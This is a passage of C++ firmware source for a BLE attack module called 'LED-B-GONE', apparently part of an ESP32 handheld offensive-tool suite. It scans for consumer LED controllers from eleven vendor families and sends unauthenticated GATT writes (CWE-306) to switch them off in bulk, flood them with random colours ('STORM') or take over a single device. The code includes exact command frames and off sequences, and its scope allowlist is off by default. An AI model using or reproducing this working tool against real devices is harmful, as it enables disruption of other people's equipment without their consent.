          if (board().input->next() == Nav::BACK || board().input->nextChar() == '\b') {
            client_.disconnect();
            lg(String("STORM done frames=") + stormFrames_);
            toBanner(ctx, "STORM fini", (String(stormFrames_) + " trames").c_str(), TXT_FOC, LIST, 800);
            return Tick::CONTINUE;
          }
        }
      }
      client_.disconnect();
    }
    stormCur_++;
    if (stormIdx_.size() == 1) delay(80);
    return Tick::CONTINUE;
  }

  // --------- PANEL (hold one connection) ---------
  void startPanel(Context& ctx) {
    using namespace ledbg;
    Target& x = g_targets[sel_];
    lg(String("panel ") + x.name + " [" + FAM_LBL[x.fam] + "]");
    if (!doConnect(client_, x)) { toBanner(ctx, "Panel", "connexion echec", color::Red, LIST, 800); return; }
    delay(150);
    if (x.fam == FAM_SP110E) {
      uint16_t e2 = findValHandle("ffe2");
      uint16_t e1 = findValHandle("ffe1");
      if (e2 != 0xFFFF) { uint8_t i0[] = {0x01,0x00}; client_.write(e2,i0,2,false); delay(50); }
      if (e1 != 0xFFFF) { uint8_t i1[] = {0x01,0xB7,0xE3,0xD5}; client_.write(e1,i1,4,false); delay(50); }
    }
    pHue_ = 0; pBri_ = 0x80; pOn_ = true; pLast_ = "pret"; panelConnected_ = true;
    st_ = PANEL; drawPanel(ctx.display, x);
  }
  static void hsv(uint8_t hue, uint8_t& r, uint8_t& g, uint8_t& bl) {
    uint8_t s = hue / 43, f = (hue % 43) * 6;
    switch (s) { case 0: r=255; g=f; bl=0; break; case 1: r=255-f; g=255; bl=0; break;
                 case 2: r=0; g=255; bl=f; break; case 3: r=0; g=255-f; bl=255; break;
                 case 4: r=f; g=0; bl=255; break; default: r=255; g=0; bl=255-f; }
  }
  Tick runPanel(Context& ctx) {
    using namespace ledbg;
    Target& x = g_targets[sel_];
    if (!client_.connected()) { client_.disconnect(); lg("panel exit"); lastSel_ = -1; st_ = LIST; return Tick::CONTINUE; }
    if (ctx.nav == Nav::BACK || ctx.key == '\b') { client_.disconnect(); lg("panel exit"); lastSel_ = -1; st_ = LIST; return Tick::CONTINUE; }
    uint16_t ch = findValHandle(writeUuidFor(x));
    bool redraw = false;
    auto send = [&](const char* lab, uint8_t* b, int n) {
      if (ch != 0xFFFF && n) { client_.write(ch, b, n, false); pLast_ = lab; lg(String("panel -> ") + lab); } };
    if (ctx.key == ' ' || ctx.nav == Nav::LEFT) {   // toggle on/off (LEFT = Nav alias for space on keyboard-less devices; SELECT/UP=bright, DOWN=colour are taken)
      pOn_ = !pOn_;
      if (!pOn_) { familyOff(client_, x); pLast_ = "OFF"; lg("panel -> OFF"); }
      else { uint8_t b[24]; int n = encColor(x.fam, b, 0xFF, 0xFF, 0xFF); send("ON(white)", b, n); }
      redraw = true;
    } else if (ctx.nav == Nav::DOWN) {          // V1 '.' = colour +
      pHue_ += 16; uint8_t r, g, bl; hsv(pHue_, r, g, bl);
      uint8_t b[24]; int n = encColor(x.fam, b, r, g, bl); send("couleur", b, n); redraw = true;
    } else if (ctx.nav == Nav::UP || ctx.nav == Nav::SELECT) {  // bright + (wraps); SELECT too so the 2-button StickS3 (no UP) can brighten
      pBri_ = (pBri_ >= 0xE0) ? 0x20 : pBri_ + 0x20;
      uint8_t b[24]; int n = encBright(x.fam, b, pBri_); send("lum", b, n); redraw = true;
    } else if (ctx.key == 'k') { pLast_ = "squat (connexion gardee)"; lg("panel squat"); redraw = true; }
    if (redraw) drawPanel(ctx.display, x);
    return Tick::CONTINUE;
  }
  void drawPanel(Display& d, ledbg::Target& x) {
    using namespace ledbg;
    uint16_t ch = findValHandle(writeUuidFor(x));
    int W = d.width(); d.clear(LB_BG);
    lbHeader(d, "PANEL", ch != 0xFFFF ? "char OK" : "char KO");
    char nm[16]; snprintf(nm, sizeof nm, "%-13.13s", x.name.c_str());
    d.setText(LB_WHITE, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 22), nm);
    lbChip(d, lay::px(d, 8), lay::px(d, 44), FAM_LBL[x.fam], FAM_COL[x.fam]);
    { uint8_t r, g, bl; hsv(pHue_, r, g, bl);
      Color c = pOn_ ? rgb565(r, g, bl) : LB_GREY;
      d.fillRoundRect(W - lay::px(d, 34), lay::px(d, 42), lay::px(d, 26), lay::px(d, 14), lay::px(d, 3), c); d.drawRoundRect(W - lay::px(d, 34), lay::px(d, 42), lay::px(d, 26), lay::px(d, 14), lay::px(d, 3), LB_WHITE); }
    char st[28]; snprintf(st, sizeof st, "state: %s", pLast_.c_str());
    d.setText(pOn_ ? LB_OK : LB_BAD, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 66), st);
    d.setText(LB_GREY, LB_BG, lay::body(d)); d.text(lay::px(d, 8), lay::px(d, 92), d.width() < 240 ? "SPC on/off .col ;bri" : "SPACE on/off   . color   ; bright");
    lbFooter(d, "k = squat (hold link)   DEL = back"); d.flush();
  }

  // --------- SETTINGS ---------
  Tick runSettings(Context& ctx) {
    using namespace ledbg;
    const int NROWS = 2 + (FAM_COUNT - 1);
    Display& d = ctx.display;
    if (setSel_ != setLast_) { drawSettings(d, NROWS); setLast_ = setSel_; }
    if (ctx.key == '\b') ctx.nav = Nav::BACK;   // V1: physical DEL = back (footer says so)
    switch (ctx.nav) {
      case Nav::BACK:   lastSel_ = -1; st_ = LIST; return Tick::CONTINUE;
      case Nav::UP:     setSel_ = (setSel_ - 1 + NROWS) % NROWS; setLast_ = -1; break;
      case Nav::DOWN:   setSel_ = (setSel_ + 1) % NROWS; setLast_ = -1; break;
      case Nav::SELECT:
        if (setSel_ == 0) { g_scopeOn = !g_scopeOn; lg(String("scope=") + (g_scopeOn ? "ON" : "OFF")); }
        else if (setSel_ == 1) { g_rssiMin += 10; if (g_rssiMin > -40) g_rssiMin = -100; lg(String("rssiMin=") + g_rssiMin); }
        else { int fi = FAM_ELK + (setSel_ - 2); g_famEnabled[fi] = !g_famEnabled[fi]; lg(String("fam ") + FAM_LBL[fi] + "=" + g_famEnabled[fi]); }
        setLast_ = -1;
        break;
      default: break;
    }
    return Tick::CONTINUE;
  }
  void drawSettings(Display& d, int NROWS) {
    using namespace ledbg;
    d.clear(theme().menuBg); int W = d.width();
    lbHeader(d, "LED-B-GONE", "config");
    const int y0 = lay::px(d, 20), lh = lay::px(d, 16), rows = (d.height() - y0 - lay::px(d, 14)) / lh;
    int top = 0;
    if (setSel_ < top) top = setSel_; if (setSel_ >= top + rows) top = setSel_ - rows + 1;
    for (int r = 0; r < rows && top + r < NROWS; r++) {
      int i = top + r, y = y0 + r * lh; bool on = (i == setSel_);
      if (on) d.fillRoundRect(lay::px(d, 1), y - lay::px(d, 1), W - lay::px(d, 2), lh - lay::px(d, 1), lay::px(d, 3), theme().menuSelBg);
      if (i == 0) {
        d.setText(on ? LB_WHITE : theme().menuTextUnfoc, on ? theme().menuSelBg : theme().menuBg, lay::title(d)); d.text(lay::px(d, 6), y + lay::px(d, 1), "Scope allowlist");
        d.setText(g_scopeOn ? LB_OK : LB_GREY, on ? theme().menuSelBg : theme().menuBg, lay::title(d)); d.text(W - lay::px(d, 34), y + lay::px(d, 1), g_scopeOn ? "ON" : "OFF");
      } else if (i == 1) {
        d.setText(on ? LB_WHITE : theme().menuTextUnfoc, on ? theme().menuSelBg : theme().menuBg, lay::title(d)); d.text(lay::px(d, 6), y + lay::px(d, 1), "RSSI min");
        char rb[12]; snprintf(rb, sizeof rb, "%d dBm", g_rssiMin);
        d.setText(LB_ACC, on ? theme().menuSelBg : theme().menuBg, lay::title(d)); d.text(W - lay::px(d, 52), y + lay::px(d, 1), rb);
      } else {
        int fi = FAM_ELK + (i - 2);
        lbChip(d, lay::px(d, 6), y + lay::px(d, 1), FAM_LBL[fi], FAM_COL[fi]);
        d.setText(g_famEnabled[fi] ? LB_OK : LB_GREY, on ? theme().menuSelBg : theme().menuBg, lay::title(d));
        d.text(W - lay::px(d, 34), y + lay::px(d, 1), g_famEnabled[fi] ? "on" : "off");
      }
    }
    lbFooter(d, "ENTER toggle   ; / . move   DEL back"); d.flush();
  }

  // --------- BANNER ---------
  Tick runBanner(Context& ctx) {
    drawBanner(ctx.display, b1_.c_str(), b2_.c_str(), bcol_);
    if (millis() >= bannerUntil_ || ctx.nav != Nav::NONE || ctx.key != 0) { lastSel_ = -1; st_ = bannerNext_; }
    return Tick::CONTINUE;
  }
};

}  // namespace evil

#elif !defined(EVIL_BLE_DISABLED)  // full BLE module below; stubbed on Core2 (classic ESP32:
                          // Bluedroid BT gated out to fit the 128K IRAM budget, see tools/build.sh)
// LED-B-GONE - faithful port of V1 src/ledbgone.h (the BLE "TV-B-Gone"):
// scan commodity BLE LED controllers (11 families), OFF sweep, STORM chaos,
// per-target Panel (color/bright/toggle/squat), and Settings (scope/rssi/family
// gates). Byte-exact frame encoders (ELK/Triones/Zengge/SP110E/Govee/iDeal/
// HiLite/BJ_LED/A0crc/Playbulb/Yeelight), pixel-exact screens (violet 0x480F
// title bar, family colour chips, signal bars, progress bar, OK/KO/skip). CWE-306
// (unauthenticated GATT writes) - owned/authorized hardware only; guards = RSSI
// floor + SD scope allowlist. V1 ran on Bluedroid; here it is NimBLE on 3.x,
// and the radio arbiter owns the stack (no BLEDevice::init/deinit). V1 kp()
// letters become ctx.key / ctx.nav. Device-agnostic: Display/Nav/key + storage.
#include <Arduino.h>
#include "ble_adv_svc.h"   // raw-ADV service-UUID match (arduino-esp32 3.x fix)
#include <cstdio>
#include <cstring>
#include <vector>
#include <string>
#include <map>
#include <BLEDevice.h>
#include <BLEScan.h>
#include <BLEClient.h>
#include <BLEUtils.h>
#include <BLEAdvertisedDevice.h>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/str_compat.h"
#include "../../core/theme.h"
#include "../../core/layout.h"  // responsive lay:: helpers (scale==1.0 on the 135px Cardputer)

namespace evil {
namespace ledbg {

// ---- palette (RGB565), mapped from the V1 LB_* / menu*Color set ----
static constexpr Color LB_BG    = color::Black;
static constexpr Color LB_HEAD  = 0x480F;   // violet title bar
static constexpr Color LB_WHITE = color::White;
static constexpr Color LB_GREY  = 0x8C71;
static constexpr Color LB_OK    = color::Green;
static constexpr Color LB_BAD   = 0xF922;
static constexpr Color LB_ACC   = color::Cyan;
static constexpr Color SEL_BG   = color::Navy;    // menuSelectedBackgroundColor
static constexpr Color TXT_UNF  = color::White;   // menuTextUnFocusedColor
static constexpr Color TXT_FOC  = color::Green;   // menuTextFocusedColor

static inline Color rgb565(uint8_t r, uint8_t g, uint8_t b) {
  return (Color)(((r & 0xF8) << 8) | ((g & 0xFC) << 3) | (b >> 3));
}

enum Fam { FAM_NONE = 0, FAM_ELK, FAM_TRIONES, FAM_ZENGGE, FAM_SP110E, FAM_GOVEE,
           FAM_IDEAL, FAM_HILITE, FAM_BJLED, FAM_A0CRC, FAM_PLAYBULB, FAM_YEELIGHT, FAM_COUNT };
static const char* FAM_LBL[FAM_COUNT] = { "-","ELK","Triones","Zengge","SP110E","Govee",
           "iDeal","HiLite","BJ_LED","A0crc","Playbulb","Yeelight" };
static const uint16_t FAM_COL[FAM_COUNT] = { 0x8410,0x07FF,0xFD20,0x07E0,0xFFE0,0x061F,
           0xF81F,0xFBE0,0xAFE5,0x867F,0xFDA0,0xF800 };

struct Target {
  BLEAdvertisedDevice dev;
  Fam    fam;
  String name;
  String addr;
  int    rssi;
};

// scan results (written by the NimBLE scan callback while SCANNING only, read by
// loop() only after the scan is stopped - no concurrent access, as V1).
static std::vector<Target> g_targets;
// per-scan runtime gates
static int  g_rssiMin = -70;
static bool g_scopeOn = false;
static bool g_famEnabled[FAM_COUNT] = { false,true,true,true,true,true,true,true,true,true,true,true };
static std::vector<String> g_scope;   // cached allowlist (upper-case), loaded per scan

static inline void lg(const String& s) { Serial.println("[LEDBG] " + s); }

// ---- family detection: name prefix first, advertised service UUID as fallback
static bool pfx(const std::string& n, const char* p) {
  size_t l = strlen(p); return n.size() >= l && memcmp(n.c_str(), p, l) == 0;
}
static Fam detect(BLEAdvertisedDevice& d) {
  std::string n = toStd(d.getName());
  auto has = [&](uint16_t u) { return evil::bleadv::hasService16(d.getPayload(), d.getPayloadLength(), u); };  // 3.x raw-ADV parse
  if (pfx(n, "ISP-") || pfx(n, "IDEAL") || pfx(n, "ideal"))              return FAM_IDEAL;
  if (pfx(n, "Yeelight Blue"))                                          return FAM_YEELIGHT;
  if (pfx(n, "BJ_LED"))                                                 return FAM_BJLED;
  if (pfx(n, "PLAYBULB") || pfx(n, "MIPOW"))                            return FAM_PLAYBULB;
  if (pfx(n, "L7161") || pfx(n, "HiLight"))                             return FAM_HILITE;
  if (pfx(n, "ELK-BLE") || pfx(n, "MELK-") || pfx(n, "LEDBLE") || pfx(n, "XROCKER")
      || pfx(n, "ELK-BLEDDM") || pfx(n, "LotusLant") || pfx(n, "Lotus")
      || pfx(n, "LED-DEMO"))                                            return FAM_ELK;
  if (pfx(n, "Triones") || pfx(n, "Dream") || pfx(n, "BRGlight") || pfx(n, "QHM-")) return FAM_TRIONES;
  if (pfx(n, "LEDnetWF") || pfx(n, "IOTBT") || pfx(n, "SURPLIFE"))      return FAM_ZENGGE;
  if (pfx(n, "SP110E") || pfx(n, "SP107E") || pfx(n, "SP105E"))         return FAM_SP110E;
  if (pfx(n, "ihoment_H6") || pfx(n, "Govee_H6") || pfx(n, "GBK_H6"))   return FAM_GOVEE;
  if (has(0xFF02))  return FAM_PLAYBULB;
  if (has(0xE031))  return FAM_A0CRC;
  if (has(0xFFD5))  return FAM_TRIONES;
  if (has(0xFFE0))  return FAM_SP110E;
  if (has(0xFFF0))  return FAM_ELK;
  return FAM_NONE;
}

static BLEUUID writeUuidFor(const Target& t) {
  switch (t.fam) {
    case FAM_ELK:
      if (t.name.startsWith("LEDBLE") || t.name.startsWith("XROCKER")) return BLEUUID((uint16_t)0xFFE1);
      return BLEUUID((uint16_t)0xFFF3);
    case FAM_TRIONES: return BLEUUID((uint16_t)0xFFD9);
    case FAM_ZENGGE:  return BLEUUID((uint16_t)0xFF01);
    case FAM_SP110E:  return BLEUUID((uint16_t)0xFFE1);
    case FAM_GOVEE:   return BLEUUID("00010203-0405-0607-0809-0a0b0c0d2b11");
    case FAM_IDEAL:   return BLEUUID("d44bc439-abfd-45a2-b575-925416129600");
    case FAM_HILITE:  return BLEUUID("6e400002-b5a3-f393-e0a9-e50e24dcca9e");
    case FAM_BJLED:   return BLEUUID("0000ee01-0000-1000-8000-00805f9b34fb");
    case FAM_PLAYBULB:return BLEUUID((uint16_t)0xFFFC);
    case FAM_A0CRC:   return BLEUUID((uint16_t)0xA031);
    case FAM_YEELIGHT:return BLEUUID((uint16_t)0xFFF1);
    default:          return BLEUUID((uint16_t)0x0000);
  }
}

static BLERemoteCharacteristic* findChar(BLEClient* cli, BLEUUID cu) {
  std::map<std::string, BLERemoteService*>* svcs = cli->getServices();
  if (!svcs) return nullptr;
  for (auto& kv : *svcs) {
    std::map<std::string, BLERemoteCharacteristic*>* chs = kv.second->getCharacteristics();
    if (!chs) continue;
    for (auto& cc : *chs) if (cc.second->getUUID().equals(cu)) return cc.second;
  }
  return nullptr;
}

// ---- byte-exact frame encoders (V1 docs/LED-B-GONE.txt) ----
static uint8_t goveeXor(const uint8_t* p) { uint8_t x = 0; for (int i = 0; i < 19; i++) x ^= p[i]; return x; }
static uint16_t crc16modbus(const uint8_t* p, int n) {
  uint16_t c = 0xFFFF;
  for (int i = 0; i < n; i++) { c ^= p[i]; for (int b = 0; b < 8; b++) c = (c & 1) ? (c >> 1) ^ 0xA001 : (c >> 1); }
  return c;
}
static const uint8_t IDEAL_OFF[16] = {0x79,0xD1,0xDB,0xA4,0x09,0x19,0xC2,0x46,0xA8,0x58,0x0A,0xE7,0xD1,0x1B,0x78,0x84};
static const uint8_t IDEAL_ON [16] = {0x84,0xDD,0x50,0x42,0x37,0x41,0x50,0x89,0x7A,0xC8,0x2F,0x39,0x11,0x09,0x68,0xA8};

static int encColor(Fam f, uint8_t* b, uint8_t r, uint8_t g, uint8_t bl) {
  switch (f) {
    case FAM_ELK:     { uint8_t t[] = {0x7E,0x00,0x05,0x03,r,g,bl,0x00,0xEF}; memcpy(b,t,9); return 9; }
    case FAM_TRIONES: { uint8_t t[] = {0x56,r,g,bl,0x00,0xF0,0xAA};          memcpy(b,t,7); return 7; }
    case FAM_SP110E:  { uint8_t t[] = {r,g,bl,0x1E};                          memcpy(b,t,4); return 4; }
    case FAM_GOVEE:   { memset(b,0,20); b[0]=0x33; b[1]=0x05; b[2]=0x02; b[3]=r; b[4]=g; b[5]=bl;
                        b[19]=goveeXor(b); return 20; }
    case FAM_ZENGGE:  { uint8_t t[] = {0x00,0x05,0x80,0x00,0x00,0x05,0xE2,0x0B,r,g,bl}; memcpy(b,t,11); return 11; }
    case FAM_HILITE:  { uint8_t t[] = {0x55,0x07,0x01,r,g,bl};        memcpy(b,t,6); return 6; }
    case FAM_BJLED:   { uint8_t t[] = {0x69,0x96,0x05,0x02,r,g,bl};   memcpy(b,t,7); return 7; }
    case FAM_PLAYBULB:{ uint8_t t[] = {0x00,r,g,bl};                  memcpy(b,t,4); return 4; }
    case FAM_A0CRC:   { uint8_t t[] = {0xA0,0x15,0x06,r,g,bl,0,0};
                        uint16_t c = crc16modbus(t,6); t[6]=c&0xFF; t[7]=(c>>8)&0xFF; memcpy(b,t,8); return 8; }
    case FAM_IDEAL:   { memcpy(b, IDEAL_ON, 16); return 16; }
    case FAM_YEELIGHT:{ char s[20]; int k = snprintf(s,sizeof s,"%u,%u,%u,100",r,g,bl);
                        while (k < 18) s[k++] = ','; memcpy(b,s,18); return 18; }
    default: return 0;
  }
}
static int encBright(Fam f, uint8_t* b, uint8_t v) {
  switch (f) {
    case FAM_ELK:     { uint8_t t[] = {0x7E,0x00,0x01,v,0x00,0x00,0x00,0x00,0xEF}; memcpy(b,t,9); return 9; }
    case FAM_SP110E:  { uint8_t t[] = {v,0xED,0x29,0x2A};                          memcpy(b,t,4); return 4; }
    case FAM_GOVEE:   { memset(b,0,20); b[0]=0x33; b[1]=0x04; b[2]=v; b[19]=goveeXor(b); return 20; }
    case FAM_HILITE:  { uint8_t t[] = {0x55,0x03,0x01,v,0x02};                      memcpy(b,t,5); return 5; }
    default: return encColor(f, b, v, v, v);
  }
}
static int encStorm(Fam f, uint8_t* b) {
  uint8_t r = esp_random(), g = esp_random(), bl = esp_random();
  if (f == FAM_IDEAL) { memcpy(b, (esp_random() & 1) ? IDEAL_ON : IDEAL_OFF, 16); return 16; }
  if (f == FAM_TRIONES && (esp_random() & 1)) {
    uint8_t mm = 0x25 + (esp_random() % 0x14), ss = 0x01;
    uint8_t t[] = {0xBB, mm, ss, 0x44}; memcpy(b, t, 4); return 4;
  }
  return encColor(f, b, r, g, bl);
}

// ---- scope allowlist + attackable gate ----
static bool inScope(const String& addr) {
  if (!g_scopeOn) return true;
  if (g_scope.empty()) return false;
  String want = addr; want.toUpperCase();
  for (auto& l : g_scope) if (l.length() && want.indexOf(l) >= 0) return true;
  return false;
}
static bool attackable(const Target& t) {
  return g_famEnabled[t.fam] && t.rssi >= g_rssiMin && inScope(t.addr);
}
static void loadScope() {
  g_scope.clear();
  storage().forEachLine("/evil/ble/ledbgone_scope.txt", [&](const String& ln) {
    String l = ln; l.trim(); l.toUpperCase();
    if (l.length()) g_scope.push_back(l);
    return true;
  });
}

// ---- blocking connect (reuses one client), family OFF sequence ----
static bool doConnect(BLEClient* cli, Target& t) {
  for (int a = 0; a < 4; a++) {
    if (cli->isConnected()) cli->disconnect();
    if (cli->connect(&t.dev)) return true;
    delay(300);
  }
  return false;
}
static bool familyOff(BLEClient* cli, Target& t) {
  delay(150);   // service resolution
  if (t.fam == FAM_SP110E) {
    BLERemoteCharacteristic* e2 = findChar(cli, BLEUUID((uint16_t)0xFFE2));
    BLERemoteCharacteristic* e1 = findChar(cli, BLEUUID((uint16_t)0xFFE1));
    if (e2) { uint8_t i0[] = {0x01,0x00};               e2->writeValue(i0, 2, false); delay(60); }
    if (!e1) return false;
    uint8_t i1[] = {0x01,0xB7,0xE3,0xD5};               e1->writeValue(i1, 4, false); delay(60);
    uint8_t o1[] = {0xB0,0x4F,0xC2,0xAB};               e1->writeValue(o1, 4, false); delay(80);
    uint8_t o2[] = {0x00,0x00,0x00,0xAB};               e1->writeValue(o2, 4, false);
    return true;
  }
  BLERemoteCharacteristic* ch = findChar(cli, writeUuidFor(t));
  if (!ch) return false;
  switch (t.fam) {
    case FAM_ELK: {
      uint8_t v0[] = {0x7E,0x00,0x04,0x00,0x00,0x00,0xFF,0x00,0xEF}; ch->writeValue(v0,9,false); delay(90);
      uint8_t v1[] = {0x7E,0x07,0x04,0x00,0x00,0x00,0x02,0x01,0xEF}; ch->writeValue(v1,9,false); delay(90);
      uint8_t v2[] = {0x7E,0x04,0x04,0x00,0x00,0x00,0xFF,0x00,0xEF}; ch->writeValue(v2,9,false); delay(90);
      if (t.name.startsWith("XROCKER")) { uint8_t xr[] = {0x7B,0xFF,0x04,0x00,0xFF,0xFF,0xFF,0xFF,0xBF}; ch->writeValue(xr,9,false); }
      return true; }
    case FAM_TRIONES: { uint8_t off[] = {0xCC,0x24,0x33}; ch->writeValue(off,3,false); return true; }
    case FAM_ZENGGE: {
      uint8_t env[] = {0x00,0x04,0x80,0x00,0x00,0x04,0x71,0x24,0x0F,0xA4}; ch->writeValue(env,10,false); delay(90);
      uint8_t raw[] = {0x71,0x24,0x0F,0xA4};                              ch->writeValue(raw,4,false);  return true; }
    case FAM_GOVEE: {
      uint8_t p[20]; memset(p,0,20); p[0]=0x33; p[1]=0x01; p[2]=0x00; p[19]=goveeXor(p);
      ch->writeValue(p,20,false); delay(90);
      uint8_t b[20]; memset(b,0,20); b[0]=0x33; b[1]=0x04; b[2]=0x14; b[19]=goveeXor(b);
      ch->writeValue(b,20,false); return true; }
    case FAM_IDEAL:   { ch->writeValue((uint8_t*)IDEAL_OFF, 16, false); return true; }
    case FAM_HILITE:  { uint8_t off[] = {0x55,0x01,0x02,0x00}; ch->writeValue(off,4,false); return true; }
    case FAM_BJLED:   { uint8_t off[] = {0x69,0x96,0x02,0x01,0x00}; ch->writeValue(off,5,false); return true; }
    case FAM_A0CRC:   { uint8_t off[] = {0xA0,0x11,0x04,0x00,0x70,0xE1}; ch->writeValue(off,6,false); return true; }
    case FAM_PLAYBULB:{ uint8_t off[] = {0x00,0x00,0x00,0x00}; ch->writeValue(off,4,false); return true; }
    case FAM_YEELIGHT:{ uint8_t off[18]; memset(off, ',', 18); off[3] = '0'; ch->writeValue(off,18,false); return true; }
    default: return false;
  }
}

// ---- NimBLE scan callback: collect LED targets (dedup by addr) ----
class ScanCB : public BLEAdvertisedDeviceCallbacks {
  void onResult(BLEAdvertisedDevice d) override {
    Fam f = detect(d);
    if (f == FAM_NONE) return;
    String addr = String(d.getAddress().toString().c_str());
    for (auto& e : g_targets) if (e.addr == addr) return;
    if (g_targets.size() >= 40) return;
    Target t; t.dev = d; t.fam = f;
    String nm = String(toStd(d.getName()).c_str());
    t.name = nm.length() ? nm : (String("(") + FAM_LBL[f] + ")");
    t.addr = addr; t.rssi = d.getRSSI();
    g_targets.push_back(t);
    lg(String("found ") + t.name + " [" + FAM_LBL[f] + "] " + t.addr + " " + t.rssi + "dBm"
       + (attackable(t) ? "" : " (hors-scope/faible)"));
  }
};

// ---- UI helpers (facade), pixel-identical to V1 lb* helpers ----
static uint8_t lb_spin = 0;
static inline char lbSpin() { static const char s[] = "|/-\\"; return s[lb_spin & 3]; }
static void lbHeader(Display& d, const char* title, const char* right = nullptr) {
  int W = d.width();
  d.fillRect(0, 0, W, lay::px(d, 16), LB_HEAD);
  d.setText(LB_WHITE, LB_HEAD, lay::body(d));
  d.text(lay::px(d, 5), lay::px(d, 4), title);
  if (right) { int tw = d.textWidth(right); d.text(W - tw - lay::px(d, 5), lay::px(d, 4), right); }
}
static void lbFooter(Display& d, const char* t) {
  int W = d.width(), H = d.height();
  d.fillRect(0, H - lay::px(d, 12), W, lay::px(d, 12), LB_HEAD);
  d.setText(LB_WHITE, LB_HEAD, lay::body(d));
  d.text(lay::px(d, 4), H - lay::px(d, 10), t);
}
static void lbChip(Display& d, int x, int y, const char* txt, uint16_t col) {
  d.setText(col, LB_BG, lay::body(d)); int tw = d.textWidth(txt);
  d.drawRoundRect(x, y, tw + lay::px(d, 6), lay::px(d, 11), lay::px(d, 2), col);
  d.text(x + lay::px(d, 3), y + lay::px(d, 2), txt);
}
static void lbBars(Display& d, int x, int y, int rssi) {
  int bars = rssi >= -50 ? 4 : rssi >= -62 ? 3 : rssi >= -72 ? 2 : rssi >= -85 ? 1 : 0;
  for (int i = 0; i < 4; i++) { int bh = lay::px(d, 2 + i * 2); d.fillRect(x + i * lay::px(d, 4), y + lay::px(d, 9) - bh, lay::px(d, 3), bh, i < bars ? LB_OK : LB_GREY); }
}
static void lbBar(Display& d, int x, int y, int w, int h, float fr, uint16_t col) {
  if (fr < 0) fr = 0; if (fr > 1) fr = 1;
  d.drawRoundRect(x, y, w, h, lay::px(d, 2), LB_GREY); int fw = (int)((w - lay::px(d, 4)) * fr);
  if (fw > 0) d.fillRoundRect(x + lay::px(d, 2), y + lay::px(d, 2), fw, h - lay::px(d, 4), lay::px(d, 1), col);
}

}  // namespace ledbg

// ===========================================================================
//  Module  (state machine over V1's blocking menu/sweep/storm/panel/settings)
// ===========================================================================
class LedBGoneModule : public Module {
 public:
  const char* name() const override { return "LED-B-Gone"; }
  uint32_t    caps() const override { return CAP_BLE | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 45; }

  bool enter(Context& ctx) override {
    using namespace ledbg;
    ctx.display.beginBuffer(8);   // flicker-free scope; off-screen canvas before BLE
    radio().acquire(Radio::BLE);
    BLEDevice::setPower(ESP_PWR_LVL_P9);
    if (!client_) client_ = BLEDevice::createClient();
    startScan();
    return true;
  }

  Tick loop(Context& ctx) override {
    using namespace ledbg;
    switch (st_) {
      case SCANNING: return runScan(ctx);
      case LIST:     return runList(ctx);
      case SWEEP:    return runSweep(ctx);
      case STORM:    return runStorm(ctx);
      case PANEL:    return runPanel(ctx);
      case SETTINGS: return runSettings(ctx);
      case BANNER:   return runBanner(ctx);
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    using namespace ledbg;
    (void)ctx;
    stopScan();
    if (client_ && client_->isConnected()) client_->disconnect();
    radio().release();   // client_ kept, never deleted (UAF lesson)
    ledbg::g_targets.clear();
    ctx.display.endBuffer();
  }

 private:
  enum St { SCANNING, LIST, SWEEP, STORM, PANEL, SETTINGS, BANNER };
  St  st_ = SCANNING;
  int sel_ = 0, lastSel_ = -1, lastCount_ = -1;
  uint32_t scanUntil_ = 0, bannerUntil_ = 0;
  St  bannerNext_ = LIST;
  String b1_, b2_; Color bcol_ = ledbg::LB_ACC;
  // sweep/storm/panel/settings cursors
  int sweepIdx_ = 0, sweepOk_ = 0, sweepKo_ = 0, sweepSkip_ = 0;
  std::vector<int> stormIdx_; size_t stormCur_ = 0; uint32_t stormFrames_ = 0;
  int setSel_ = 0, setLast_ = -1;
  bool panelConnected_ = false; uint8_t pHue_ = 0, pBri_ = 0x80; bool pOn_ = true; String pLast_ = "pret";
  ledbg::ScanCB cb_;
  BLEClient* client_ = nullptr;
  BLEScan*   scan_ = nullptr;

  void startScan() {
    using namespace ledbg;
    g_targets.clear();
    loadScope();
    scan_ = BLEDevice::getScan();
    scan_->setAdvertisedDeviceCallbacks(&cb_, false);
    scan_->setActiveScan(true);
    scan_->setInterval(45);
    scan_->setWindow(30);
    scan_->clearResults();
    scan_->start(0, nullptr, false);   // continuous; stopped after 5s
    scanUntil_ = millis() + 5000;
    st_ = SCANNING;
    lg("scan start");
  }
  void stopScan() {
    using namespace ledbg;
    if (scan_) { scan_->stop(); scan_->setAdvertisedDeviceCallbacks(nullptr); scan_->clearResults(); }
  }
  void toBanner(Context& ctx, const char* l1, const char* l2, Color col, St next, uint32_t ms = 1200) {
    (void)ctx; b1_ = l1; b2_ = l2 ? l2 : ""; bcol_ = col; bannerNext_ = next;
    bannerUntil_ = millis() + ms; st_ = BANNER;
  }
  void drawBanner(Display& d, const char* l1, const char* l2, Color col) {
    using namespace ledbg;
    d.clear(LB_BG); lbHeader(d, "LED-B-GONE");
    d.setText(col, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 44), l1);
    if (l2 && l2[0]) { d.setText(LB_GREY, LB_BG, lay::body(d)); d.text(lay::px(d, 8), lay::px(d, 72), l2); }
    d.flush();
  }

  // --------- SCANNING ---------
  Tick runScan(Context& ctx) {
    using namespace ledbg;
    Display& d = ctx.display;
    d.clear(LB_BG); lbHeader(d, "LED-B-GONE");
    d.setText(TXT_FOC, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 44), "Scan BLE...");
    d.setText(LB_GREY, LB_BG, lay::body(d)); d.text(lay::px(d, 8), lay::px(d, 72), "familles LED (5s)");
    d.flush();
    if (millis() >= scanUntil_) {
      stopScan();
      lg(String("scan done, ") + (int)g_targets.size() + " LED target(s)");
      sel_ = 0; lastSel_ = -1; lastCount_ = -1; st_ = LIST;
    }
    return Tick::CONTINUE;
  }

  // --------- LIST ---------
  Tick runList(Context& ctx) {
    using namespace ledbg;
    int N = (int)g_targets.size();
    if (sel_ >= N) sel_ = N ? N - 1 : 0;
    if (sel_ != lastSel_ || N != lastCount_) { drawTargets(ctx.display); lastSel_ = sel_; lastCount_ = N; }
    switch (ctx.nav) {
      case Nav::BACK:   return Tick::DONE;
      case Nav::UP:     if (N) { sel_ = (sel_ - 1 + N) % N; } break;
      case Nav::DOWN:   if (N) { sel_ = (sel_ + 1) % N; } break;
